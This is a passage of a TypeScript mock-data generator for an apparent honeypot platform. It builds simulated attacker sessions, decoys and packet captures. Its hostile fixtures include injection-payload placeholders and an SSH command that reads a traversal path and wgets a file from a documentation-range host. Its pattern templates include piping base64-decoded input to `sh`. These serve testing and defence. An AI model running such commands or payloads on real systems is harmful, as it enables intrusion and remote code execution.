/**
 * UNVERIFIED — not captured from a reference system.
 *
 * The mock's shared world: decoys, sensors, actors and sessions, deterministic from the seed and
 * a fixed "now" (no clock reads). Sessions are generated once as contract `SessionSummary` rows
 * with search facets; their transactions, replay frames and packet capture are built on demand
 * (`material`) from the same per-session generator, so a detail always agrees with its row.
 *
 * Data rules: addresses from the documentation ranges (RFC 5737, RFC 3849), AS numbers from the
 * documentation range (RFC 5398), `.example` names, illustrative responses that carry
 * `X-Mock-Data: illustrative` and no product banner. Digests of captures are labels, not hashes of
 * the served bytes; frame and body digests are real SHA-256 of the frame bytes.
 */

import type * as S from '../../schemas';
import { toBase64, utf8 } from '@/lib/bytes';
import { createRng, type Rng } from '@/lib/random';
import { sha256Hex } from '@/lib/sha256';
import { HOSTILE } from '../hostile';
import {
  ACTOR_CLASSES,
  ACTOR_NAMES,
  ASES,
  DIRECTORY,
  EXPOSURE_ASSETS,
  GENERIC_USERNAMES,
  PERSONA_ORGS,
  PRODUCTS,
  PRODUCT_BY_KEY,
  REGIONS,
  SHELL_SCRIPTS,
  SSH_CLIENTS,
  STAGE_WEIGHTS,
  TOKEN_KINDS,
  TOOLS,
  USER_AGENTS,
  type ProductDef,
  type VulnDef,
} from './catalog';
import {
  artifactDigest,
  artifactIndexOf,
  buildSharedRecords,
  personaIdOfDecoy,
  type MockAlert,
  type MockApproval,
  type MockArtifact,
  type MockCase,
  type MockKillSwitch,
  type MockPersona,
  type MockProfileVersion,
} from './shared';
import {
  buildPcap,
  htmlPage,
  httpRequest,
  httpResponse,
  smb2Frame,
  type PcapSegment,
} from './wire';

/** The digest of the packet capture a recording lists; `capture_sha256` names its manifest. */
export function pcapDigestOf(manifestSha256: string): string {
  return sha256Hex(utf8(`pcap:${manifestSha256}`));
}

export { EXPOSURE_ASSETS, PRODUCTS, PRODUCT_BY_KEY } from './catalog';
export {
  ARTIFACT_COUNT,
  CASE_COUNT,
  HOSTILE_ARTIFACT_INDEX,
  PROFILE_SIGNING_KEY,
  SPARE_PERSONAS,
  artifactDigest,
  artifactIndexOf,
  labelledId,
  personaIdOfDecoy,
  productPacks,
  type MockAlert,
  type MockApproval,
  type MockArtifact,
  type MockBundle,
  type MockCase,
  type MockKillSwitch,
  type MockPersona,
  type MockProfileVersion,
  type SharedRecords,
} from './shared';

const SECOND = 1000;
const MINUTE = 60 * SECOND;
const HOUR = 60 * MINUTE;
const DAY = 24 * HOUR;
/** How far back the generated sessions reach. */
export const WORLD_SPAN_MS = 30 * DAY;

const B32 = '0123456789abcdefghjkmnpqrstvwxyz';

/** A typed identifier (`ses_`, `act_`…): prefix and 26 base32 characters, UUIDv7-shaped. */
export function typedId(rng: Rng, prefix: string): string {
  let s = B32[rng.int(0, 7)] ?? '0';
  for (let i = 0; i < 25; i++) s += B32[rng.int(0, 31)] ?? '0';
  return `${prefix}_${s}`;
}

/** RFC 3339 in UTC with milliseconds. */
export function iso(ms: number): string {
  return new Date(ms).toISOString();
}

/** A deterministic hex digest-shaped label (not a real hash of anything). */
export function fakeSha256(label: string): string {
  const rng = createRng(label);
  let s = '';
  for (let i = 0; i < 64; i++) s += '0123456789abcdef'[rng.int(0, 15)];
  return s;
}

// --- Types --------------------------------------------------------------------------------

export interface WorldOptions {
  seed: number;
  /** The fixed "now", epoch milliseconds. */
  now: number;
  /** Number of generated sessions (the hostile fixtures come on top). */
  sessions: number;
}

export type DecoyHealthState = 'healthy' | 'degraded' | 'down' | 'burned';

export interface MockSensor {
  id: string;
  region: string;
}

export interface MockDecoy {
  id: string;
  host: string;
  ip: string;
  /** Organisation the decoy presents (its persona's organisation name). */
  persona: string;
  /** The persona the decoy presents (`World.personas`). */
  personaId: string;
  profile: string;
  productKey: string;
  product: string;
  exposure: S.ExposureClass;
  sensorId: string;
  health: DecoyHealthState;
}

export interface MockActor {
  id: string;
  name: string;
  sourceClass: S.SourceClass;
  ips: readonly string[];
  tool: string;
  asn: (typeof ASES)[number];
}

/** Values of a session's transactions, for search (free text and `event.*` fields). */
export interface SessionFacets {
  datasets: string[];
  urls: string[];
  userAgents: string[];
  methods: string[];
  statuses: number[];
  principals: string[];
  commands: string[];
  fileNames: string[];
  fidelities: S.Fidelity[];
  asn: number;
  country: string;
}

export interface MockSession {
  summary: S.SessionSummary;
  facets: SessionFacets;
  startedMs: number;
  productKey: string;
  exposure: S.ExposureClass;
  hostile: boolean;
}

export interface SessionMaterial {
  detail: S.SessionDetail;
  frames: S.ReplayFrame[];
}

export interface MockTokenTrip {
  id: string;
  at: number;
  /** The honeytoken that tripped (one honeytoken per trip; the honeytokens mock owns it). */
  tokenId: string;
  /** Kind of that honeytoken. */
  kind: S.HoneytokenKind;
  decoyId: string;
  sourceIp: string;
  /** The alert the trip raised (`World.alerts`), for every fourth trip. */
  alertId: string | null;
}

export interface MockNovelty {
  id: string;
  created: number;
  score: number;
  sources: number;
  state: S.CandidateState;
  template: string;
}

export interface World {
  readonly seed: number;
  readonly now: number;
  readonly sensors: readonly MockSensor[];
  readonly decoys: readonly MockDecoy[];
  readonly actors: readonly MockActor[];
  /** Newest first. */
  readonly sessions: readonly MockSession[];
  /** Sessions carrying the hostile fixtures (HTTP first, then SSH). */
  readonly hostileSessionIds: readonly string[];
  readonly tokenTrips: readonly MockTokenTrip[];
  readonly novelty: readonly MockNovelty[];
  /** First time each vulnerability was seen in the sessions, epoch ms. */
  readonly firstSeen: ReadonlyMap<string, number>;
  /**
   * Records more than one module shows (`./shared.ts`): one persona per decoy plus spare ones,
   * profile versions, captured files, alerts, cases, kill switches and the approvals naming them.
   */
  readonly personas: readonly MockPersona[];
  readonly profileVersions: readonly MockProfileVersion[];
  readonly artifacts: readonly MockArtifact[];
  readonly alerts: readonly MockAlert[];
  readonly cases: readonly MockCase[];
  readonly killSwitches: readonly MockKillSwitch[];
  readonly approvals: readonly MockApproval[];
  session(id: string): MockSession | undefined;
  persona(id: string): MockPersona | undefined;
  decoy(id: string): MockDecoy | undefined;
  actor(id: string): MockActor | undefined;
  /** Transactions, replay frames and evidence links of a session (cached). */
  material(id: string): SessionMaterial | undefined;
  /**
   * A recording object the platform made, by digest: a session's sealed manifest (its
   * `capture_sha256`) or the packet capture that manifest lists (`pcapDigestOf`).
   */
  recording(sha256: string): Uint8Array | undefined;
  /** The session whose packet capture the digest names. */
  pcapOwner(sha256: string): string | undefined;
}

// --- Session plans -------------------------------------------------------------------------

type Step =
  | {
      kind: 'http';
      gap: number;
      method: string;
      target: string;
      status: number;
      ua: string;
      headers: (readonly [string, string])[];
      body: string;
      source: S.ResponseSource;
      fidelity: S.Fidelity;
      stage: S.AttackStage | null;
      fileName: string | null;
    }
  | {
      kind: 'auth';
      gap: number;
      service: 'ssh' | 'smb' | 'http';
      principal: string;
      result: S.AuthResult;
      source: S.ResponseSource;
    }
  | {
      kind: 'command';
      gap: number;
      command: string;
      output: string;
      source: S.ResponseSource;
      fidelity: S.Fidelity;
    };

interface Plan {
  protocol: 'http' | 'ssh' | 'smb';
  port: number;
  sourcePort: number;
  sshClient: string | null;
  steps: Step[];
}

interface Draft {
  id: string;
  label: string;
  started: number;
  decoy: MockDecoy;
  product: ProductDef;
  actor: MockActor | null;
  sourceIp: string;
  sourceClass: S.SourceClass;
  vuln: VulnDef | null;
  stage: S.AttackStage | null;
  hostile: 'http' | 'ssh' | null;
}

const RECON_PATHS = [
  '/',
  '/robots.txt',
  '/.env',
  '/favicon.ico',
  '/login',
  '/admin/',
  '/.git/HEAD',
];

const COMMAND_OUTPUT: Record<string, string> = {
  'uname -a': 'Linux srv01 5.15.0-illustrative #1 SMP x86_64 GNU/Linux',
  'uname -m': 'x86_64',
  id: 'uid=0(root) gid=0(root) groups=0(root)',
  whoami: 'root',
  nproc: '4',
  w: ' 12:00:00 up 41 days,  1 user,  load average: 0.08, 0.03, 0.01',
  'free -m':
    '              total        used        free\nMem:           7954        1210        5873',
};

function stageAtLeast(stage: S.AttackStage | null, min: S.AttackStage): boolean {
  const order: S.AttackStage[] = [
    'check',
    'trigger',
    'payload_delivery',
    'execution',
    'interactive',
  ];
  return stage !== null && order.indexOf(stage) >= order.indexOf(min);
}

function planSession(d: Draft, rng: Rng): Plan {
  const protocol: Plan['protocol'] =
    d.hostile === 'ssh' ? 'ssh' : d.hostile === 'http' ? 'http' : rng.pick(d.product.protocols);
  const port = d.product.ports[protocol] ?? (protocol === 'ssh' ? 22 : 443);
  const sourcePort = rng.int(32768, 60999);
  const steps: Step[] = [];
  const twin = d.product.twinCapable;
  const baseSource: S.ResponseSource = 'replica';
  const degrade = rng.chance(0.05);

  if (d.hostile === 'http') {
    steps.push(
      {
        kind: 'http',
        gap: 0,
        method: 'GET',
        target: `/search?q=${HOSTILE.markup}`,
        status: 200,
        ua: HOSTILE.crlf,
        headers: [
          ['Referer', HOSTILE.scriptUrl],
          ['X-Forwarded-For', HOSTILE.attribute],
          ['Cookie', `lang=${HOSTILE.template}`],
        ],
        body: '',
        source: 'replica',
        fidelity: 'exact',
        stage: 'check',
        fileName: null,
      },
      {
        kind: 'auth',
        gap: 1200,
        service: 'http',
        principal: HOSTILE.markup,
        result: 'rejected',
        source: 'replica',
      },
      {
        kind: 'http',
        gap: 2300,
        method: 'POST',
        target: `/upload/${HOSTILE.traversal}`,
        status: 200,
        ua: HOSTILE.crlf,
        headers: [['Content-Disposition', `attachment; filename="${HOSTILE.bidiFileName}"`]],
        body: `${HOSTILE.formula}\n${HOSTILE.sqlInjection}\n${HOSTILE.template}`,
        source: 'degraded',
        fidelity: 'degraded',
        stage: 'payload_delivery',
        fileName: HOSTILE.bidiFileName,
      },
    );
    return { protocol, port, sourcePort, sshClient: null, steps };
  }
  if (d.hostile === 'ssh') {
    steps.push(
      {
        kind: 'auth',
        gap: 0,
        service: 'ssh',
        principal: HOSTILE.sqlInjection,
        result: 'rejected',
        source: 'replica',
      },
      {
        kind: 'auth',
        gap: 900,
        service: 'ssh',
        principal: 'root',
        result: 'accepted',
        source: 'replica',
      },
      {
        kind: 'command',
        gap: 3000,
        command: `echo ${HOSTILE.terminalEscape}`,
        output: HOSTILE.terminalEscape,
        source: 'dressed_twin',
        fidelity: 'synthetic',
      },
      {
        kind: 'command',
        gap: 2500,
        command: `cat ${HOSTILE.traversal}; wget http://192.0.2.10/${HOSTILE.bidiFileName}`,
        output: `${HOSTILE.markup}\n${HOSTILE.control}`,
        source: 'dressed_twin',
        fidelity: 'synthetic',
      },
    );
    return { protocol, port, sourcePort, sshClient: `SSH-2.0-${HOSTILE.attribute}`, steps };
  }

  const brute =
    d.vuln === null &&
    (d.sourceClass === 'commodity_bot' ||
      d.sourceClass === 'hands_on_operator' ||
      d.sourceClass === 'targeted') &&
    (protocol !== 'http' || (d.product.loginRequest !== null && rng.chance(0.5)));
  const principals =
    d.sourceClass === 'targeted'
      ? DIRECTORY.map((e) => e.username)
      : (GENERIC_USERNAMES as readonly string[]);

  if (protocol === 'http') {
    const ua = rng.pick(USER_AGENTS);
    const recon = rng.int(0, d.vuln ? 1 : 4);
    for (let i = 0; i < recon; i++)
      steps.push({
        kind: 'http',
        gap: i === 0 ? 0 : rng.int(200, 4000),
        method: 'GET',
        target: rng.pick(RECON_PATHS),
        status: rng.pick([200, 404, 404, 302]),
        ua,
        headers: [],
        body: '',
        source: baseSource,
        fidelity: 'exact',
        stage: null,
        fileName: null,
      });
    if (d.vuln) {
      const order: S.AttackStage[] = ['check', 'trigger', 'payload_delivery', 'execution'];
      const reach = d.stage === 'interactive' ? 3 : Math.max(0, order.indexOf(d.stage ?? 'check'));
      for (let s = 0; s <= reach; s++) {
        const [method, target] = d.vuln.requests[s % d.vuln.requests.length] ?? ['GET', '/'];
        const stage = order[s] ?? 'check';
        const live = stageAtLeast(stage, 'payload_delivery') && twin;
        const source: S.ResponseSource =
          degrade && s === reach ? 'degraded' : live ? 'twin' : baseSource;
        steps.push({
          kind: 'http',
          gap: steps.length === 0 ? 0 : rng.int(300, 9000),
          method,
          target,
          status: rng.pick([200, 200, 500, 403]),
          ua,
          headers: [],
          body: method === 'POST' ? 'payload=illustrative' : '',
          source,
          fidelity: source === 'degraded' ? 'degraded' : live ? 'real' : 'exact',
          stage,
          fileName: stage === 'payload_delivery' && rng.chance(0.4) ? `x${rng.id(4)}.sh` : null,
        });
      }
    } else if (brute) {
      const attempts = rng.int(2, 30);
      for (let i = 0; i < attempts; i++)
        steps.push({
          kind: 'auth',
          gap: steps.length === 0 ? 0 : rng.int(400, 6000),
          service: 'http',
          principal: rng.pick(principals),
          result: 'rejected',
          source: baseSource,
        });
    }
    if (steps.length === 0)
      steps.push({
        kind: 'http',
        gap: 0,
        method: 'GET',
        target: '/',
        status: 200,
        ua,
        headers: [],
        body: '',
        source: baseSource,
        fidelity: 'exact',
        stage: null,
        fileName: null,
      });
    return { protocol, port, sourcePort, sshClient: null, steps };
  }

  const service = protocol;
  const interactive = protocol === 'ssh' && d.stage === 'interactive';
  const attempts = brute || interactive ? rng.int(1, interactive ? 4 : 40) : rng.int(1, 3);
  for (let i = 0; i < attempts; i++)
    steps.push({
      kind: 'auth',
      gap: i === 0 ? 0 : rng.int(300, 5000),
      service,
      principal: rng.pick(principals),
      result: interactive && i === attempts - 1 ? 'accepted' : 'rejected',
      source: baseSource,
    });
  if (interactive) {
    const script = rng.pick(SHELL_SCRIPTS);
    const source: S.ResponseSource = twin ? 'twin' : 'dressed_twin';
    for (const command of script)
      steps.push({
        kind: 'command',
        gap: rng.int(1500, 25000),
        command,
        output: COMMAND_OUTPUT[command] ?? '',
        source,
        fidelity: twin ? 'real' : 'synthetic',
      });
  }
  return {
    protocol,
    port,
    sourcePort,
    sshClient: protocol === 'ssh' ? rng.pick(SSH_CLIENTS) : null,
    steps,
  };
}

function facetsOf(plan: Plan, actorAsn: (typeof ASES)[number]): SessionFacets {
  const f: SessionFacets = {
    datasets: [],
    urls: [],
    userAgents: [],
    methods: [],
    statuses: [],
    principals: [],
    commands: [],
    fileNames: [],
    fidelities: [],
    asn: actorAsn.number,
    country: actorAsn.country,
  };
  const add = <T>(list: T[], v: T) => {
    if (!list.includes(v)) list.push(v);
  };
  if (plan.sshClient) add(f.userAgents, plan.sshClient);
  for (const s of plan.steps) {
    if (s.kind === 'http') {
      add(f.datasets, 'rshoney.http');
      add(f.urls, s.target);
      add(f.userAgents, s.ua);
      add(f.methods, s.method);
      add(f.statuses, s.status);
      add(f.fidelities, s.fidelity);
      if (s.fileName) add(f.fileNames, s.fileName);
    } else if (s.kind === 'auth') {
      add(f.datasets, 'rshoney.credential');
      add(f.principals, s.principal);
    } else {
      add(f.datasets, 'rshoney.command');
      add(f.commands, s.command);
      add(f.fidelities, s.fidelity);
    }
  }
  return f;
}

function severityOf(d: Draft, credentials: number): S.Severity {
  if (d.hostile) return 'high';
  if (d.sourceClass === 'research_scanner' || d.sourceClass === 'own_tooling')
    return 'informational';
  if (d.decoy.exposure === 'internal')
    return stageAtLeast(d.stage, 'execution') ? 'critical' : 'high';
  if (stageAtLeast(d.stage, 'execution')) return 'critical';
  if (d.vuln && d.product.weRun) return stageAtLeast(d.stage, 'trigger') ? 'high' : 'medium';
  if (d.vuln) return 'low';
  if (credentials > 0) return d.sourceClass === 'targeted' ? 'medium' : 'low';
  return 'informational';
}

// --- World ---------------------------------------------------------------------------------

function docIpv4(rng: Rng, block: 0 | 1 | 2, min = 1, max = 254): string {
  const prefix = ['192.0.2', '198.51.100', '203.0.113'][block];
  return `${prefix}.${rng.int(min, max)}`;
}

function attackerIp(rng: Rng): string {
  if (rng.chance(0.08))
    return `2001:db8:${rng.int(1, 0xffff).toString(16)}::${rng.int(1, 0xffff).toString(16)}`;
  return rng.chance(0.5) ? docIpv4(rng, 0) : docIpv4(rng, 1, 1, 199);
}

export function createWorld(options: WorldOptions): World {
  const { seed, now } = options;
  const root = createRng(seed);

  const sensors: MockSensor[] = REGIONS.map((region, i) => ({
    id: typedId(root.fork(`sensor${i}`), 'sns'),
    region,
  }));

  const decoys: MockDecoy[] = [];
  PRODUCTS.forEach((product, pi) => {
    const count = product.kind === 'edge' ? 3 : 2;
    for (let n = 0; n < count; n++) {
      const r = root.fork(`decoy${pi}.${n}`);
      const org = r.pick(PERSONA_ORGS);
      const internal = n === count - 1 && r.chance(0.5);
      const exposure: S.ExposureClass = internal
        ? 'internal'
        : org.branded
          ? 'external_branded'
          : 'external_unattributed';
      const id = typedId(r, 'dcy');
      decoys.push({
        id,
        host: `${product.key}-${n + 1}.${org.domain}`,
        ip: internal ? docIpv4(r, 1, 200, 254) : docIpv4(r, 2),
        persona: org.name,
        personaId: personaIdOfDecoy(id),
        profile: product.profile,
        productKey: product.key,
        product: product.product,
        exposure,
        sensorId: r.pick(sensors).id,
        health: r.weighted([
          ['healthy', 20],
          ['degraded', 2],
          ['down', 1],
          ['burned', 1],
        ] as const),
      });
    }
  });
  const decoyWeights = decoys.map(
    (d) =>
      [d, d.exposure === 'internal' ? 0.15 : d.exposure === 'external_branded' ? 1.2 : 1] as const,
  );

  const actors: MockActor[] = ACTOR_NAMES.map((name, i) => {
    const r = root.fork(`actor${i}`);
    const sourceClass = r.weighted(ACTOR_CLASSES);
    const ips = Array.from({ length: r.int(1, 6) }, () => attackerIp(r));
    const tools =
      sourceClass === 'exploit_sprayer'
        ? TOOLS.exploit
        : sourceClass === 'commodity_bot'
          ? TOOLS.brute
          : TOOLS.exploit;
    return {
      id: typedId(r, 'act'),
      name,
      sourceClass,
      ips: [...new Set(ips)],
      tool: r.pick(tools),
      asn: r.pick(ASES),
    };
  });
  const actorWeights = actors.map((a, i) => [a, 1 + (i % 5)] as const);

  const drafts: Draft[] = [];
  for (let i = 0; i < options.sessions; i++) {
    const r = root.fork(`s${i}`);
    const offset = Math.floor(WORLD_SPAN_MS * Math.pow(r.next(), 1.3));
    const decoy = r.weighted(decoyWeights);
    const product = PRODUCT_BY_KEY.get(decoy.productKey) ?? (PRODUCTS[0] as ProductDef);
    const actor = r.chance(0.6) ? r.weighted(actorWeights) : null;
    const sourceClass: S.SourceClass =
      actor?.sourceClass ??
      r.weighted([
        ['commodity_bot', 6],
        ['research_scanner', 3],
        ['own_tooling', 0.3],
      ] as const);
    const eligible = product.vulns.filter((v) => offset < v.firstSeenDaysAgo * DAY);
    const exploitP =
      sourceClass === 'exploit_sprayer' ? 0.9 : sourceClass === 'research_scanner' ? 0.3 : 0.4;
    const vuln = eligible.length > 0 && r.chance(exploitP) ? r.pick(eligible) : null;
    let stage: S.AttackStage | null = vuln
      ? sourceClass === 'research_scanner'
        ? 'check'
        : r.weighted(STAGE_WEIGHTS)
      : null;
    if (
      (sourceClass === 'hands_on_operator' || sourceClass === 'targeted') &&
      product.protocols.includes('ssh') &&
      r.chance(0.35)
    )
      stage = 'interactive';
    drafts.push({
      id: typedId(r, 'ses'),
      label: `s${i}`,
      started: now - offset - r.int(0, 59) * SECOND,
      decoy,
      product,
      actor,
      sourceIp: actor ? r.pick(actor.ips) : attackerIp(r),
      sourceClass,
      vuln: stage === 'interactive' && !vuln ? null : vuln,
      stage,
      hostile: null,
    });
  }
  // Hostile fixtures: recent enough to appear in the default 24 h views.
  const hostileDecoy = decoys.find((d) => d.productKey === 'wordpress') ?? (decoys[0] as MockDecoy);
  const sshDecoy = decoys.find((d) => d.productKey === 'openssh') ?? (decoys[0] as MockDecoy);
  for (const [kind, decoy, ago] of [
    ['http', hostileDecoy, 2 * HOUR],
    ['ssh', sshDecoy, 5 * HOUR],
  ] as const) {
    const r = root.fork(`hostile-${kind}`);
    drafts.push({
      id: typedId(r, 'ses'),
      label: `hostile-${kind}`,
      started: now - ago,
      decoy,
      product: PRODUCT_BY_KEY.get(decoy.productKey) ?? (PRODUCTS[0] as ProductDef),
      actor: null,
      sourceIp: kind === 'http' ? '192.0.2.66' : '2001:db8:66::66',
      sourceClass: 'targeted',
      vuln: null,
      stage: kind === 'ssh' ? 'interactive' : 'payload_delivery',
      hostile: kind,
    });
  }

  const draftById = new Map<string, Draft>();
  const sessions: MockSession[] = drafts.map((d) => {
    draftById.set(d.id, d);
    const plan = planSession(d, createRng(`${seed}:${d.label}:plan`));
    let t = d.started;
    for (const s of plan.steps) t += s.gap;
    const credentials = plan.steps.filter((s) => s.kind === 'auth').length;
    const sources = [...new Set(plan.steps.map((s) => s.source))];
    const capture =
      !d.hostile && createRng(`${seed}:${d.label}:cap`).chance(0.1)
        ? null
        : fakeSha256(`capture:${seed}:${d.id}`);
    const summary: S.SessionSummary = {
      id: d.id,
      started_at: iso(d.started),
      ended_at: iso(t + 150),
      source_ip: d.sourceIp,
      destination_port: plan.port,
      protocol: plan.protocol,
      decoy_id: d.decoy.id,
      profile: d.decoy.profile,
      sensor_id: d.decoy.sensorId,
      actor_id: d.actor?.id ?? null,
      severity: severityOf(d, credentials),
      source_class: d.sourceClass,
      max_stage: d.stage,
      vulns: d.vuln ? [d.vuln.id] : [],
      response_sources: sources,
      transaction_count: plan.steps.length,
      credential_count: credentials,
      capture_sha256: capture,
    };
    return {
      summary,
      facets: facetsOf(
        plan,
        d.actor?.asn ?? ASES[createRng(d.sourceIp).int(0, ASES.length - 1)] ?? ASES[0],
      ),
      startedMs: d.started,
      productKey: d.product.key,
      exposure: d.decoy.exposure,
      hostile: d.hostile !== null,
    };
  });
  sessions.sort((a, b) => b.startedMs - a.startedMs || a.summary.id.localeCompare(b.summary.id));
  const byId = new Map(sessions.map((s) => [s.summary.id, s]));
  const captureOwner = new Map<string, string>();
  const pcapOwner = new Map<string, string>();
  for (const s of sessions)
    if (s.summary.capture_sha256) {
      captureOwner.set(s.summary.capture_sha256, s.summary.id);
      pcapOwner.set(pcapDigestOf(s.summary.capture_sha256), s.summary.id);
    }

  const firstSeen = new Map<string, number>();
  for (const s of sessions)
    for (const v of s.summary.vulns ?? []) {
      const prev = firstSeen.get(v);
      if (prev === undefined || s.startedMs < prev) firstSeen.set(v, s.startedMs);
    }

  const tokenTrips: MockTokenTrip[] = Array.from({ length: 80 }, (_, i) => {
    const r = root.fork(`trip${i}`);
    return {
      id: typedId(r, 'trp'),
      at: now - Math.floor(WORLD_SPAN_MS * r.next()),
      tokenId: typedId(r.fork('token'), 'tok'),
      kind: 'credential' as S.HoneytokenKind,
      decoyId: r.pick(decoys).id,
      sourceIp: attackerIp(r),
      alertId: null as string | null,
    };
  }).sort((a, b) => b.at - a.at);
  // Kinds by position in time order, as the honeytokens mock shows them.
  tokenTrips.forEach((t, i) => {
    t.kind = TOKEN_KINDS[i % TOKEN_KINDS.length] ?? 'credential';
  });

  const TEMPLATES = [
    'POST /api/<*>/exec?cmd=<*>',
    'GET /<*>/../../<*>/passwd',
    'POST /cgi-bin/<*>.cgi body=<*>;wget <*>',
    'GET /<*>?redirect=<*>%0d%0a<*>',
    'SSH exec: echo <*> | base64 -d | sh',
    'POST /remote/<*> with oversized <*> header',
  ];
  const states: S.CandidateState[] = [
    'new',
    'new',
    'triaging',
    'known_variant',
    'confirmed_new',
    'dismissed',
  ];
  const novelty: MockNovelty[] = Array.from({ length: 14 }, (_, i) => {
    const r = root.fork(`novelty${i}`);
    return {
      id: typedId(r, 'nov'),
      created: now - Math.floor(10 * DAY * r.next()),
      score: Math.round(r.next() * 1000) / 1000,
      sources: r.int(1, 40),
      state: r.pick(states),
      template: r.pick(TEMPLATES),
    };
  }).sort((a, b) => b.score - a.score);

  const cache = new Map<string, SessionMaterial>();
  const recordings = new Map<string, Uint8Array>();

  function build(id: string): { material: SessionMaterial; pcap: Uint8Array | null } | undefined {
    const d = draftById.get(id);
    const row = byId.get(id);
    if (!d || !row) return undefined;
    const plan = planSession(d, createRng(`${seed}:${d.label}:plan`));
    const r = createRng(`${seed}:${d.label}:material`);
    const transactions: S.TransactionRecord[] = [];
    const frames: S.ReplayFrame[] = [];
    const links: S.EvidenceLink[] = [];
    const segments: PcapSegment[] = [];
    const asn = d.actor?.asn ?? ASES.find((a) => a.number === row.facets.asn) ?? ASES[0];
    const host = d.decoy.host;
    let at = d.started;
    let terminalStarted = false;
    const replayHref = (kind: S.ReplayKind) =>
      `/api/v1/sessions/${encodeURIComponent(id)}/replay?kind=${kind}`;

    const frame = (
      bytes: Uint8Array,
      kind: S.ReplayKind,
      direction: S.FrameDirection,
      ms: number,
      txn: string,
    ): string => {
      const sha = sha256Hex(bytes);
      frames.push({
        index: frames.length,
        at: iso(ms),
        offset_ms: Math.max(0, ms - d.started),
        kind,
        direction,
        origin: 'recorded',
        data_b64: toBase64(bytes.subarray(0, 65536)),
        length: bytes.length,
        media_type: 'application/octet-stream',
        sha256: sha,
        transaction: txn,
        truncated: bytes.length > 65536,
      });
      segments.push({ at: ms, fromClient: direction === 'client_to_server', payload: bytes });
      return sha;
    };

    plan.steps.forEach((step, seq) => {
      at += step.gap;
      const txn = typedId(r, 'txn');
      const response: S.ResponseBlock = {
        source: step.source,
        fidelity: step.kind === 'auth' ? 'exact' : step.fidelity,
        route: step.kind === 'http' ? `${step.method} ${step.target.split('?')[0] ?? '/'}` : null,
      };
      const event: S.Event = {
        '@timestamp': iso(at),
        event: {
          dataset:
            step.kind === 'http'
              ? 'rshoney.http'
              : step.kind === 'auth'
                ? 'rshoney.credential'
                : 'rshoney.command',
          kind: 'event',
          category:
            step.kind === 'auth'
              ? ['authentication']
              : step.kind === 'http'
                ? ['network', 'web']
                : ['process'],
          type: step.kind === 'auth' ? ['start'] : ['access'],
          action:
            step.kind === 'http'
              ? 'http-request'
              : step.kind === 'auth'
                ? 'credential-attempt'
                : 'command',
          outcome:
            step.kind === 'auth' ? (step.result === 'accepted' ? 'success' : 'failure') : 'unknown',
          sequence: seq,
        },
        source: {
          ip: d.sourceIp,
          port: plan.sourcePort,
          as: { number: asn.number, organization: { name: asn.name } },
          geo: { country_iso_code: asn.country },
        },
        destination: { ip: d.decoy.ip, port: plan.port, domain: host },
        network: { transport: 'tcp', protocol: plan.protocol },
        related: {
          ip: [d.sourceIp, d.decoy.ip],
          user: step.kind === 'auth' ? [step.principal] : [],
        },
        rshoney: {
          session: { id },
          transaction: { id: txn, sequence: seq },
          decoy: {
            id: d.decoy.id,
            persona: d.decoy.persona,
            profile: d.decoy.profile,
            exposure: d.decoy.exposure,
          },
          sensor: { id: d.decoy.sensorId },
          response,
          attribution: {
            source_class: d.sourceClass,
            stage:
              step.kind === 'http' ? step.stage : step.kind === 'command' ? 'interactive' : null,
            vuln: d.vuln ? [d.vuln.id] : [],
            technique: d.vuln ? [...d.vuln.techniques] : step.kind === 'auth' ? ['T1110'] : [],
            tool: d.actor?.tool ?? null,
            confidence: d.actor ? 0.6 + r.int(0, 35) / 100 : null,
          },
          actor: d.actor ? { id: d.actor.id, confidence: 0.7 + r.int(0, 25) / 100 } : null,
        },
      };
      const record: S.TransactionRecord = { id: txn, at: iso(at), event };

      if (step.kind === 'http') {
        const path = step.target.split('?')[0] ?? '/';
        const query = step.target.includes('?')
          ? step.target.slice(step.target.indexOf('?') + 1)
          : null;
        event.url = {
          original: step.target,
          path,
          query,
          domain: host,
          scheme: 'https',
          port: plan.port,
        };
        event.user_agent = { original: step.ua };
        const reqBytes = httpRequest(
          step.method,
          step.target,
          host,
          step.ua,
          step.headers,
          step.body,
        );
        const resBody = htmlPage(
          step.status === 200 ? 'Welcome' : `Error ${step.status}`,
          'illustrative mock response',
        );
        const resBytes = httpResponse(
          step.status,
          step.status === 200
            ? 'OK'
            : step.status === 404
              ? 'Not Found'
              : step.status === 302
                ? 'Found'
                : 'Error',
          'text/html; charset=utf-8',
          resBody,
          at + 40,
        );
        event.http = {
          version: '1.1',
          request: {
            method: step.method,
            bytes: reqBytes.length,
            body: { bytes: utf8(step.body).length },
          },
          response: { status_code: step.status, bytes: resBytes.length, mime_type: 'text/html' },
        };
        (event.rshoney as S.Rshoney).http = {
          host,
          raw_target: step.target,
          request_headers: [
            { name: 'Host', value: host },
            { name: 'User-Agent', value: step.ua },
            ...step.headers.map(([name, value]) => ({ name, value })),
          ],
          header_order: ['Host', 'User-Agent', ...step.headers.map(([n]) => n)].join(','),
        };
        if (step.fileName) {
          // The file is one of the world's artifacts (`World.artifacts`), named by its label.
          event.file = {
            name: step.fileName,
            size: utf8(step.body).length,
            hash: { sha256: artifactDigest(seed, artifactIndexOf(id, step.fileName)) },
          };
        }
        record.request_sha256 = frame(reqBytes, 'http', 'client_to_server', at, txn);
        record.response_sha256 = frame(resBytes, 'http', 'server_to_client', at + 40, txn);
        links.push(
          {
            kind: 'request',
            sha256: record.request_sha256,
            href: replayHref('http'),
            transaction: txn,
          },
          {
            kind: 'response',
            sha256: record.response_sha256,
            href: replayHref('http'),
            transaction: txn,
          },
        );
      } else if (step.kind === 'auth') {
        event.user = { name: step.principal };
        (event.rshoney as S.Rshoney).credential = {
          principal: step.principal,
          result: step.result,
          service: step.service,
          mechanism: 'password',
          secret_kind: 'plaintext',
          secret: { state: 'redacted' },
          secret_hash: fakeSha256(`secret:${seed}:${txn}`),
          honey_account: step.result === 'accepted',
        };
        if (plan.protocol === 'ssh')
          (event.rshoney as S.Rshoney).ssh = {
            client_version: plan.sshClient,
            auth: { username: step.principal, method: 'password', attempt: seq + 1 },
          };
        if (plan.protocol === 'smb') {
          const r2 = createRng(`${seed}:${txn}:smb`);
          segments.push(
            {
              at,
              fromClient: true,
              payload: smb2Frame(r2, 1, seq, `${step.principal}@WORKGROUP`, false),
            },
            {
              at: at + 30,
              fromClient: false,
              payload: smb2Frame(r2, 1, seq, 'STATUS_LOGON_FAILURE', true),
            },
          );
        }
      } else {
        event.process = { command_line: step.command, name: step.command.split(' ')[0] ?? null };
        (event.rshoney as S.Rshoney).ssh = {
          client_version: plan.sshClient,
          exec: { command: step.command },
        };
